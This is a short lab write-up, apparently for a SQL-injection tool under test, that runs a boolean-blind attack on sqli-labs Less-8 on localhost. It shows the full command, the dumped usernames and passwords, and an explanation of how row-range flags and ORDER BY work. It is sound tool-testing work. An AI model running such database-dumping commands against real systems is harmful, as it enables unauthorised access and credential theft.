# LAB-14 — sqli-labs Less-8 (pure boolean-blind) and row ranges

**Target** `http://127.0.0.1:8081/Less-8/?id=1`
**Transcript** [`../transcripts/LAB-14-sqlilabs-less8-blind.txt`](../transcripts/LAB-14-sqlilabs-less8-blind.txt)

Less-8 is the blind variant: the page prints `You are in...........` when the
query matches and nothing when it does not. No error text, no data reflected.

## The run

This lab also exercises the row-range flags, extracting a slice of a table and
only two of its columns:

```sh
sqlex -u "http://127.0.0.1:8081/Less-8/?id=1" -t B -b --flush-session --threads 8 \
      --banner --current-db -D security -T users -C "username,password" --start 1 --stop 3 --dump
```

## Result

```
[INFO] banner: '5.5.44-0ubuntu0.14.04.1'
[INFO] current database: 'security'

[INFO] dumping table 'security.users' (3 rows)
+----------+----------+
| username | password |
+----------+----------+
| admin    | admin    |
| admin1   | admin1   |
| admin2   | admin2   |
+----------+----------+
```

567 requests, 0.6s.

## Reading `--start` / `--stop` correctly

The three rows returned are **not** ids 1–3 (`Dumb`, `Angelina`, `Dummy`). They
are rows 1–3 of the result ordered by the columns being dumped — `admin`,
`admin1`, `admin2` alphabetically.

That follows from the fix in [FIXES.md #6](../FIXES.md): every per-column query
now carries the same explicit `ORDER BY` so that row *n* is the same record in
each of them. The trade-off is that row *n* is defined by that sort order, not by
physical order or primary key. If you need a specific record, select it with
`-C` and a predicate rather than by offset.

Without that ordering the slice would still have returned three rows — just with
`username` and `password` taken from different records, which is the failure mode
that makes a dump untrustworthy rather than obviously broken.
